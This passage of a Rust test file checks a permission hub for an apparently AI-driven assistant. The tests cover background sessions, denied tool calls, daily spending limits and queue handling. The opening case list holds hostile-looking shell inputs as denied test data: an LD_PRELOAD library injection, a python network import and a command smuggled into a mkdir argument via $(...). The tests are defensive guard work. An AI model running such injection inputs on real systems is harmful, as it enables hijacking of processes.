            json!({"command": "python3 -c 'import urllib.request'"}),
            false,
        ),
        ("Bash", json!({"command": "bash script.sh"}), false),
        ("Bash", json!({"command": "archyctl dream --now"}), false),
        (
            "Bash",
            json!({"command": "LD_PRELOAD=/tmp/x.so mkdir y"}),
            false,
        ),
        (
            "Bash",
            json!({"command": "mkdir \"$(python3 -c 'print(1)')\""}),
            false,
        ),
        (
            "mcp__archentic__dream_accept",
            json!({"id": "d20261203-1"}),
            false,
        ),
        (
            "mcp__archentic__persona_update",
            json!({"tone": "x"}),
            false,
        ),
        ("mcp__archentic__memory_add", json!({"fact": "x"}), false),
        ("mcp__archentic__notices_pending", json!({}), false),
        (
            "mcp__archentic__request_open",
            json!({"title": "x", "next_step": "y", "background": true}),
            false,
        ),
        (
            "mcp__archentic__notice_add",
            json!({"text": "x", "priority": "urgent"}),
            false,
        ),
        ("mcp__archentic__notice_add", json!({"text": "x"}), true),
        (
            "mcp__archentic__request_update",
            json!({"id": "r1", "note": "x"}),
            true,
        ),
        ("mcp__archentic__desktop_theme_set", json!({}), true), // deferred: decided at the call
    ];
    for (n, (tool, input, _)) in cases.iter().enumerate() {
        send(
            &mut f,
            3,
            permission(&n.to_string(), &bg, tool, input.clone()),
        );
    }
    // changes wait for their snapshot
    tokio::time::sleep(Duration::from_millis(20)).await;
    while let Ok(m) = f.rx.try_recv() {
        f.hub.handle(m);
    }
    let mut d = decisions(&drain(&mut t));
    d.sort_by_key(|d| d.0.parse::<usize>().unwrap());
    let allowed: Vec<bool> = d.into_iter().map(|d| d.1).collect();
    let want: Vec<bool> = cases.iter().map(|c| c.2).collect();
    assert_eq!(allowed, want);
    // the module call itself, with its declared change: not in the background
    let (reply, mut rx) = tokio::sync::oneshot::channel();
    f.hub.handle(HubMsg::Authorize {
        tool: "mcp__archentic__desktop_theme_set".into(),
        input: json!({}),
        declared_risk: Some("change".into()),
        reply,
        lane: Some(Lane::Background),
    });
    let a = rx.try_recv().unwrap();
    assert!(!a.allow);
    // and through the core's endpoint: no new background work, no urgent notice, no wake-up
    // every minute
    let r = op_in(&mut f, background("Noch eins"), Some(Lane::Background));
    assert_eq!(r.unwrap_err(), BACKGROUND_NO_MORE);
    let r = op_in(
        &mut f,
        AgendaOp::NoticeAdd(NoticeAddArgs {
            text: "x".into(),
            priority: Some("urgent".into()),
        }),
        Some(Lane::Background),
    );
    assert_eq!(r.unwrap_err(), BACKGROUND_NO_MORE);
    let r = op_in(
        &mut f,
        AgendaOp::RequestUpdate(RequestUpdateArgs {
            id: "r1".into(),
            wake_at: Some("2026-12-02T12:01:00+01:00".into()),
            ..Default::default()
        }),
        Some(Lane::Background),
    );
    assert!(r.unwrap_err().contains("at least 30 minutes"));
    op_in(
        &mut f,
        AgendaOp::RequestUpdate(RequestUpdateArgs {
            id: "r1".into(),
            wake_at: Some("2026-12-02T14:00:00+01:00".into()),
            ..Default::default()
        }),
        Some(Lane::Background),
    )
    .unwrap();
}

#[tokio::test]
async fn calls_with_a_lane_belong_to_that_lane_not_to_a_grant() {
    let mut f = fixture(berlin(12, 0, 0));
    let mut s = connect(&mut f, 1, Role::Surface, "shell");
    let mut t = connect(&mut f, 3, Role::Thinker, "thinker");
    op(&mut f, background("Mail")).unwrap();
    let bg = thinks(&drain(&mut t))[0].0.clone();
    send(
        &mut f,
        3,
        permission("m", &bg, "mcp__archentic__mail_send", json!({"to": "lena"})),
    );
    drain(&mut t);
    // the person's own turn calls the same module tool: asked, not refused as background
    send(
        &mut f,
        1,
        Event::Ask {
            text: "Schreib Lena".into(),
            source: Source::Text,
            client_ref: None,
            voice: None,
        },
    );
    let main = thinks(&drain(&mut t))[0].0.clone();
    drain(&mut s);
    let (reply, _rx) = tokio::sync::oneshot::channel();
    f.hub.handle(HubMsg::Authorize {
        tool: "mail_send".into(),
        input: json!({"to": "lena"}),
        declared_risk: Some("outside".into()),
        reply,
        lane: Some(Lane::Main),
    });
    assert!(
        drain(&mut s)
            .iter()
            .any(|e| matches!(e, Event::ConfirmRequest { .. })),
        "the person is asked"
    );
    // an action log entry of the background session gets its turn, not the main one
    f.hub.handle(HubMsg::Action {
        entry: ActionEntry {
            risk: None,
            snapshots: Vec::new(),
            ts_ms: 1,
            turn_id: None,
            kind: "mcp".into(),
            tool: "mcp__archentic__request_update".into(),
            input: json!({}),
            decision: "info".into(),
            reason: String::new(),
        },
        lane: Some(Lane::Background),
    });
    let log = std::fs::read_to_string(f.hub.store.action_log_path()).unwrap();
    let last: serde_json::Value = serde_json::from_str(log.lines().last().unwrap()).unwrap();
    assert_eq!(last["turn_id"], json!(bg));
    assert_ne!(bg, main);
}

#[tokio::test]
async fn a_closed_request_in_the_queue_does_not_hold_up_the_next() {
    let mut f = fixture(berlin(12, 0, 0));
    let _s = connect(&mut f, 1, Role::Surface, "shell");
    let mut t = connect(&mut f, 3, Role::Thinker, "thinker");
    op(&mut f, background("Eins")).unwrap();
    op(&mut f, background("Zwei")).unwrap();
    op(&mut f, background("Drei")).unwrap();
    let first = thinks(&drain(&mut t))[0].0.clone();
    op(
        &mut f,
        AgendaOp::RequestClose(RequestCloseArgs {
            id: "r2".into(),
            outcome: "lass das".into(),
            dropped: Some(true),
        }),
    )
    .unwrap();
    send(&mut f, 3, done(&first, Some(0.01), None));
    let th = thinks(&drain(&mut t));
    assert_eq!(th.len(), 1);
    assert_eq!(th[0].5.as_deref(), Some("r3"));
}

#[tokio::test]
async fn a_run_out_of_budget_asks_and_an_error_keeps_its_cost() {
    let mut f = fixture(berlin(12, 0, 0));
    let mut s = connect(&mut f, 1, Role::Surface, "shell");
    let mut t = connect(&mut f, 3, Role::Thinker, "thinker");
    op(&mut f, background("Suche")).unwrap();
    let bg = thinks(&drain(&mut t))[0].0.clone();
    // the thinker stops it by itself (budget used up): reported as cancelled
    send(
        &mut f,
        3,
        Event::ThinkDone {
            turn_id: bg,
            cost_usd: Some(0.5),
            usage: Usage::default(),
            session_id: Some("sess-b".into()),
            cancelled: true,
        },
    );
    let req = f.hub.agenda.requests.get("r1").unwrap();
    assert_eq!(req.header.state, RequestState::Waiting);
    assert_eq!(req.header.session_id.as_deref(), Some("sess-b"));
    advance(&mut f, 6);
    let n = notices_of(&drain(&mut s));
    assert_eq!(n.len(), 1);
    assert!(n[0].0.contains("nicht fertig geworden"), "{n:?}");
    // the person says go on: the request's session works on it again
    let text = op(
        &mut f,
        AgendaOp::RequestUpdate(RequestUpdateArgs {
            id: "r1".into(),
            state: Some("open".into()),
            note: Some("Ja, mach weiter.".into()),
            ..Default::default()
        }),
    )
    .unwrap();
    assert!(text.contains("background again"), "{text}");
    let th = thinks(&drain(&mut t));
    assert_eq!(th.len(), 1);
    assert_eq!(th[0].6.as_deref(), Some("sess-b"));
    // an error with a cost: the cost counts
    send(
        &mut f,
        3,
        Event::ThinkError {
            turn_id: th[0].0.clone(),
            message: "API down".into(),
            cost_usd: Some(0.2),
        },
    );
    let req = f.hub.agenda.requests.get("r1").unwrap();
    assert_eq!(req.header.cost_usd, 0.7);
    assert_eq!(f.hub.agenda.spent_today(), 0.7);
}

#[tokio::test]
async fn background_money_of_a_day_has_a_limit() {
    let mut f = fixture(berlin(12, 0, 0));
    f.hub.agenda.config.background_daily_usd = 0.6;
    let mut s = connect(&mut f, 1, Role::Surface, "shell");
    let mut t = connect(&mut f, 3, Role::Thinker, "thinker");
    op(&mut f, background("Eins")).unwrap();
    op(&mut f, background("Zwei")).unwrap();
    let first = thinks(&drain(&mut t))[0].0.clone();
    send(&mut f, 3, done(&first, Some(0.6), None));
    assert!(thinks(&drain(&mut t)).is_empty(), "nothing more today");
    let req = f.hub.agenda.requests.get("r2").unwrap();
    assert_eq!(
        req.header.wake_at.as_deref(),
        Some("2026-12-03T08:00:00+01:00")
    );
    advance(&mut f, 6);
    let n = notices_of(&drain(&mut s));
    assert!(
        n.iter().any(|(t, _)| t.contains("Für heute ist das Geld")),
        "{n:?}"
    );
    // kept over a restart of the core
    let spent = std::fs::read_to_string(f.dir.join(BACKGROUND_SPENT_FILE)).unwrap();
    assert!(spent.contains("0.6"), "{spent}");
    // next morning it goes on
    tick_at(&mut f, berlin(12, 0, 0) + chrono::Duration::hours(20));
    let th = thinks(&drain(&mut t));
    assert_eq!(th.len(), 1);
    assert_eq!(th[0].5.as_deref(), Some("r2"));
}

#[tokio::test]
async fn a_replacing_thinker_gets_the_queued_lane_run() {
    let mut f = fixture(berlin(12, 0, 0));
    let _s = connect(&mut f, 1, Role::Surface, "shell");
    let mut t = connect(&mut f, 3, Role::Thinker, "thinker");
    op(&mut f, background("Eins")).unwrap();
    op(&mut f, background("Zwei")).unwrap();
    assert_eq!(thinks(&drain(&mut t)).len(), 1);
    // the first run lost the thinker once already
    f.hub.agenda.background.running.as_mut().unwrap().attempts = 1;
    // a new thinker replaces the old one before its connection is seen as closed
    let mut t2 = connect(&mut f, 4, Role::Thinker, "thinker");
    let th = thinks(&drain(&mut t2));
    assert_eq!(th.len(), 1, "the queued run goes to the new thinker");
    assert_eq!(th[0].5.as_deref(), Some("r2"));
}
